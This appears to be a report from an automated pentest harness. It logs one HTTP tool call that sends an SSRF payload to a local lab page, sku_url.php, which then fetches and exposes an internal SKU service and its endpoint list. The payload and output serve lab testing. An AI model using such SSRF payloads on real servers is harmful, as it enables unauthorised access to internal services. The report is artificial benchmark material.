# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssrf_internal_api_4455
- **Call ID**: 3Ecee0tReicWSNGqgkvwXYR6ppE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (286 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 36
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2F
[info] remote 127.0.0.1:8081 is open
[info] dns: 151ns, connect: 207.906µs, server: 20.538016ms, total: 21.594606ms
[info] response: HTTP/1.1 200 OK (body size: 1139)
[info] request packet [size:286] saved to /home/djx/yakit-projects/temp/http-request-3353761333.txt
[info] response packet [size:1338] saved to /home/djx/yakit-projects/temp/http-response-2681222312.txt
[info] response packet (1338 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:26:16 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1139

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
